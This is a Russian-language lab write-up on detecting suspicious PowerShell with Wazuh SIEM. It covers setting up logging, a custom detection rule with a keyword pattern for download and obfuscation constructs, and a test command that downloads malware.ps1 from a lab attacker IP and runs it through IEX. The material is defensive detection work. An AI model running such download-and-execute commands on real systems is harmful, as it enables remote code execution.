# Сценарий 03. Обнаружение подозрительной активности PowerShell

## 1. Цель

Настроить сбор и анализ событий PowerShell в Windows для выявления потенциально подозрительных команд и действий.

Разработать пользовательское правило обнаружения характерных строк и конструкций в содержимом выполняемых PowerShell-скриптов.

## 2. MITRE ATT&CK

- **Тактика:** Execution
- **Техника:** T1059.001 — PowerShell

Ссылка: https://attack.mitre.org/techniques/T1059/001/

## 3. Используемая инфраструктура

| Компонент | Значение |
|---|---|
| Сервер мониторинга | Ubuntu Server / Wazuh Manager |
| Целевая система | Windows 10 / Wazuh Agent |
| Атакующая машина | Kali Linux |
| IP целевой системы | 192.168.3.30 |
| IP атакующей машины | 192.168.3.50 |
| Источник событий | `Microsoft-Windows-PowerShell/Operational` |

## 4. Источник событий

В Windows через PowerShell был скачан и разархивирован Sysmon:

```
Invoke-WebRequest -Uri "https://download.sysinternals.com/files/Sysmon.zip" -OutFile "$env:TEMP\Sysmon.zip"

Expand-Archive -Path "$env:TEMP\Sysmon.zip" -DestinationPath "$env:TEMP\Sysmon"
```

Далее из официального репозитория был скачан конфигурационный файл SwiftOnSecurity, который необходим для логирования событий Windows:

```
Invoke-WebRequest -Uri "https://raw.githubusercontent.com/SwiftOnSecurity/sysmon-config/master/sysmonconfig-export.xml" -OutFile "$env:TEMP\sysmonconfig.xml"

& "$env:TEMP\Sysmon\Sysmon64.exe" -accepteula -i "$env:TEMP\sysmonconfig.xml"
```

Было включено глубокое логирование всех выполняемых скриптов PowerShell, которое называется `ScriptBlockLogging`. Оно необходимо для контроля запусков PowerShell-скриптов.

```
New-Item -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Force

Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Name "EnableScriptBlockLogging" -Value 1
```

Дополнительно была включена функция `Module Logging`:

```
New-Item -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging" -Force

Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging" -Name "EnableModuleLogging" -Value 1
```

На Wazuh Agent настроен сбор журнала с помощью следующего фрагмента конфигурации в `C:\Program Files (x86)\ossec-agent\ossec.conf`:

```
<localfile>
  <location>Microsoft-Windows-Sysmon/Operational</location>
  <log_format>eventchannel</log_format>
</localfile>

<localfile>
  <location>Microsoft-Windows-PowerShell/Operational</location>
  <log_format>eventchannel</log_format>
</localfile>
```

Wazuh Agent передаёт полученные события из журнала PowerShell Operational на Wazuh Manager для дальнейшего анализа.

## 5. Правило обнаружения

На Wazuh Manager было добавлено новое пользовательское правило в файл локальных правил: `/var/ossec/etc/rules/local_rules.xml`

Для выявления потенциально подозрительных конструкций используется пользовательское правило с идентификатором `100003`.

```
<rule id="100003" level="12">
  <if_group>powershell</if_group>
  <field name="win.eventdata.scriptBlockText" type="pcre2">(?i)(downloadstring|downloadfile|invoke-expression|iex\s|-enc\s|-encodedcommand|bypass|hidden|frombase64string)</field>
  <description>Suspicious PowerShell activity: DownloadString detected</description>
  <mitre>
    <id>T1059.001</id>
  </mitre>
  <group>suspicious_powershell,</group>
</rule>
```

### Логика работы

- `id="100003"` — это ID из диапазона 100000–119999, зарезервированного под пользовательские правила.
- `level="12"` — задаёт уровень серьёзности оповещения.
- `if_group` — позволяет правилу сработать, если ранее уже было зафиксировано совпадение с определённой группой правил. 
- `field name="win.eventdata.scriptBlockText"` — работает по событию Script Block Logging, которое определяет содержимое команды.
- `description` — описание правила, которое будет отображено в логах.
- `mitre` — блок для конкретной техники MITRE ATT&CK.
- `group` — указывает к какой группе относится данное правило.

При выполнении заданных условий анализируется содержимое поля `win.eventdata.scriptBlockText` и ищутся характерные признаки потенциально подозрительной активности, в результате Wazuh Manager формирует оповещение.

## 6. Проведение тестирования

Для проверки работоспособности правила в Windows PowerShell была выполнена тестовая команда, которая скачивает с веб-сервера атакующей машины файл `malware.ps1` и сразу же его выполняет:

```
powershell.exe -Command "IEX (New-Object Net.WebClient).DownloadString('http://192.168.3.50/malware.ps1')"
```

Атакующая машина должна быть в сети, но поднимать на ней веб-сервер не обязательно: правило должно сработать уже из-за наличия подозрительных ключевых слов в самой команде, даже если скачивание завершится с ошибкой.

## 7. Результат

В ходе тестирования были получены события PowerShell и обнаружены совпадения с заданным шаблоном, после чего Wazuh Manager сформировал оповещение по пользовательскому правилу 100003.

В результате проверки подтверждено:

- появление события в журнале PowerShell Operational;
- регистрация события Event ID 4104;
- передача события Wazuh Agent на Wazuh Manager;
- срабатывание пользовательского правила;
- формирование оповещения в Wazuh SIEM.

## 8. Выводы

В ходе сценария реализовано обнаружение подозрительной строки в скрипте PowerShell.

Используемое правило позволяет выявлять наличие подозрительных конструкции и формировать соответствующие оповещения в Wazuh SIEM.